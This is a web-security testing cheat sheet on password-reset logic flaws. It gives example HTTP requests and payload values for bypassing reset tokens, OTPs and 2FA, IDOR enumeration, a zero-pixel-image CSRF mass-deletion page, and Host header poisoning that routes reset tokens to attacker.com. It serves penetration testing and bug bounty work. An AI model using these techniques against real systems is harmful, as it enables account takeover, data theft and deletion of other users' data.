# Password Reset Logic Flaws

Server-side logic errors in password reset/change flows enabling ATO without valid creds. Covers token validation bypass, current-password field removal, OTP bypass via default/zero codes, IDOR on reset endpoints, 2FA response manipulation, registration approval bypass chained with IDOR, remember-me cookie cracking.

---

## 1. Token Validation Bypass (Username Field Trusted Over Token)

Some apps fail to re-validate reset token at form submission. Token only checked when user visits reset URL, not when submitting new password.

**Attack:**
1. Request reset for own account → obtain valid reset URL with token.
2. Visit reset URL, intercept form submission.
3. Delete token parameter (or blank value) from POST body.
4. Change `username` to victim's.
5. Submit — app may accept and reset victim's password.

**Variants to test:**
- Delete value, keep parameter: `token=`
- Delete entire token parameter
- Keep only `username` in body

**Key insight:** Backend trusts `username` field in POST body vs deriving target account from validated token.

---

## 2. Password Change Without Current Password (Field Removal vs Empty Value)

**Distinction:** Empty string vs omitting parameter are different at HTTP layer. Some apps validate presence not correctness — if field absent, validation skipped entirely.

Original request (JSON-encoded form parameter):

```http
POST /ci/ajaxRequest/sendForm HTTP/1.1
Host: target.example.com
Cookie: <session-cookies>
Content-Type: application/x-www-form-urlencoded

f_tok=<token>&form=[{"name":"Contact.NewPassword","value":"NewPass123!","required":true,"currentValue":"OldPassword"}]&updateIDs={"asset_id":null,"product_id":null,"serial_no":null,"i_id":null}
```

Remove `currentValue` field from JSON:

```http
POST /ci/ajaxRequest/sendForm HTTP/1.1
Host: target.example.com
Cookie: <session-cookies>
Content-Type: application/x-www-form-urlencoded

f_tok=<token>&form=[{"name":"Contact.NewPassword","value":"AttackerPass123!","required":true}]&updateIDs={"asset_id":null,"product_id":null,"serial_no":null,"i_id":null}
```

If server changes password without validating current → field enforced client-side only.

**Testing:**
- Intercept change requests, ID current/new password params.
- Test removing current password field (vs emptying).
- Test empty string, null, different data types.

**Notes:**
- Requires active session for target (XSS, fixation, CSRF).
- With XSS → full ATO chain.

---

## 3. OTP Bypass via Zero/Default Code

Some reset flows expose URL in browser address bar or redirect parameters before OTP verification. Endpoint then accepts static/zero-filled OTP.

**Reset flow exposing URL:**
1. User enters email at `https://target.example.com/reset-password`.
2. Browser redirects to OTP page containing reset URL in `ld`, `redirect`, `next`, `url`:
   ```
   https://target.example.com/otp/page?otp_type=132&email=victim@example.com&ld=https://target.example.com/resetpassword?e=BASE64_EMAIL
   ```
3. `ld` parameter contains actual reset URL.

**Bypass:**

Extract URL from `ld`:
```
https://target.example.com/resetpassword?e=BASE64_EMAIL
```

Append `&otpcode=000000`:
```
https://target.example.com/resetpassword?e=BASE64_EMAIL&otpcode=000000
```

If server accepts zero-filled OTP without validation → reset form presented.

**Values to try for `otp`, `otpcode`, `code`, `token`:**
- `000000` (zero-filled)
- `111111`, `123456` (defaults)
- Empty: `&otpcode=`
- No parameter (omit)

**Testing:**
1. Capture full URL at each reset step, including OTP pages.
2. Look for reset URLs in query parameters.
3. If OTP numeric, check rate limits. 6-digit = 1M possibilities — brute-forceable without rate limit.
4. Check if OTP appears in HTTP response body/headers.

---

## 4. IDOR on Reset Error Response — Email Disclosure by Sequential User ID

Reset link: `https://target.example.com/account/password-reset?userid=1234&key=abcdef`

Invalid `key` → confirmation endpoint:
```json
{"valid": false, "email": "victim@example.com"}
```

Iterating `userid=1`, `userid=2`, etc. with any invalid key → every email disclosed.

**Reproduction:**
1. Request own reset — note `userid` in link.
2. Submit confirmation with `userid=<target>&key=<invalid-random>`.
3. Observe: `{"valid": false, "email": "<victim-email>"}`.
4. Enumerate `userid` to harvest all emails.

**Why IDOR:** Response leaks user resource (email) by sequential, guessable identifier without verifying access. Auth check (`key`) never required to trigger disclosure.

---

## 5. IDOR on Reset Endpoint + 2FA Response Manipulation

**IDOR in reset:**

```http
POST /api/reset_password HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"id": 1234, "new_password": "attacker_password"}
```

Change `id` to victim's. Password reset for target.

**2FA response manipulation:**

Server's 2FA response is simple boolean. Client checks response to grant access.

```http
POST /api/verify_2fa HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"code": "123456"}
```

Intercept response in Caido, change `false`→`true`. Client grants access regardless of code.

**Testing checklist:**

```bash
# Test for IDOR in password reset
# Look for numeric or predictable IDs in password reset requests
# Create two test accounts and attempt to reset one from the other

# Test for 2FA response manipulation
# Intercept 2FA verification response in Caido
# Check if the response is a simple boolean (true/false, 0/1, success/failure)
# Modify the response and check if the client grants access
```

**Key design flaws:**
- Client-side 2FA = critical error — must be server-enforced.
- Response manipulation (false→true) frequently effective — always check if security decisions made client-side.

---

## 6. Registration Approval Bypass via Password Reset + IDOR Chain

### Step 1: Register Account

Submit registration with any email. Response: "wait for approval."

### Step 2: Bypass Activation via Password Reset

```http
POST /account/password/reset HTTP/1.1
Host: target.example.com

email=attacker@freemail.com
```

App sends password setup URL despite no approval:
```
http://target.example.com/account/password?id=hash_here&another_unique_id=hash_here
```

Set password, log in — account active without approval.

**Why it works:** Reset flow only checks if email exists, not whether approved.

### Step 3: Escalate Access with Corporate Email

Re-register with corporate email. App may auto-approve recognized corporate domains.

### Step 4: Exploit IDOR on Transaction Endpoints

```http
POST /transaction/report/list HTTP/1.1
Host: target.example.com
Cookie: [session]

transactionid=31337&page=1&sort=asc&size=15
```

Change `transactionid` to access other customers' data.

### Step 5: Escalate CSRF via Method Override (POST→GET)

Delete endpoint accepts GET despite POST design:

```
GET /transaction/report/delete?numberId=31337 HTTP/1.1
```

Mass-deletion CSRF via zero-pixel images:

```html
<html>
<body>
<img src="https://target.example.com/transaction/report/delete?numberId=31337" width="0" height="0" border="0">
<img src="https://target.example.com/transaction/report/delete?numberId=31338" width="0" height="0" border="0">
<!-- ... more IDs ... -->
</body>
</html>
```

### Step 6: Account Blocking via Email Collision

Update profile email to match another user's → two accounts share email with different IDs → app may block both permanently → DoS.

**Testing checklist:**

```bash
# Check if password reset works on unactivated/unapproved accounts
# 1. Register → 2. Immediately try password reset → 3. Check if reset link arrives

# After gaining access, check every endpoint for IDOR:
# - No CSRF tokens in state-changing requests
# - Sequential numeric IDs in parameters
# - No authorization headers beyond session cookie

# Test HTTP method override: convert POST endpoints to GET
```

---

## 7. Password Reset Poisoning via Host Header

App generates reset link dynamically using incoming `Host` header.

**Attack flow:**
1. Submit forgot-password form for victim.
2. Intercept, replace `Host` with `attacker.com`.
   - If `Host` filtered: try `X-Forwarded-Host: attacker.com`
   - Other: `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`
3. App generates email containing `https://attacker.com/reset?token=<token>`.
4. Victim clicks → attacker captures token from server log.
5. Use token against legitimate app to reset victim's password.

---

## 8. Remember-Me Cookie Cracking (Offline, Bypasses MFA)

**Common weak constructions:**
- `base64(username:password)` — trivially reversible
- `base64(username:md5(password))` — offline crackable
- `md5(username + timestamp)` — guessable if timestamp range known
- `username + ":" + md5(password)` without salt

**Testing:**
1. Create test account, enable "remember me".
2. Decode cookie (Base64, hex, URL).
3. Identify structure: contains username? Changes when password changes?
4. If contains hash, ID algorithm, attempt offline crack.

**Key risk:** Cookies bypass login form → bypass login-page rate limiting + MFA. Stealing victim's remember-me cookie + offline crack → plaintext password.

---

## 9. Password Change Endpoint Brute-Force (Bypassing Login Rate Limits)

**Conditions:**
- Accepts `username`/`user` in POST body vs deriving from session.
- Accessible without active session for target.
- Different/no lockout vs main login.

**Attack:**
1. Log in to own account, capture normal change request.
2. Submit change requests with victim's username, brute-force `current-password`.
3. Distinguish correct vs incorrect by response differences.

**Why bypasses lockout:** Lockout counter tied to login endpoint separately from change-password.

---

## Quick Reference: Test Checklist

| Attack | Where to look | Key manipulation |
|--------|--------------|-----------------|
| Token validation bypass | POST /reset-password | Remove `token`; change `username` |
| Current password field removal | POST /change-password (JSON) | Remove `currentValue` from JSON |
| OTP zero/default bypass | Reset URL in `ld`/`redirect` | Append `&otpcode=000000` |
| IDOR email disclosure | GET /password-reset?userid=X&key=Y | Enumerate `userid` w/ invalid `key`, check JSON |
| IDOR reset + 2FA bypass | POST /api/reset_password | Change `id`; intercept 2FA response, flip `true` |
| Registration approval bypass | POST /account/password/reset | Reset password for unapproved account |
| IDOR on transactions | POST /transaction/report/list | Change `transactionid` to other customers |
| HTTP method override CSRF | GET /transaction/report/delete | POST→GET, deliver via `<img src=...>` |
| Host header poisoning | POST /forgot-password | `Host:`/`X-Forwarded-Host:` → attacker domain |
| Remember-me cookie cracking | Cookie after "stay logged in" | Decode, ID formula, crack offline |
| Change-password brute-force | POST /change-password | Replace `username`; brute `current-password` |
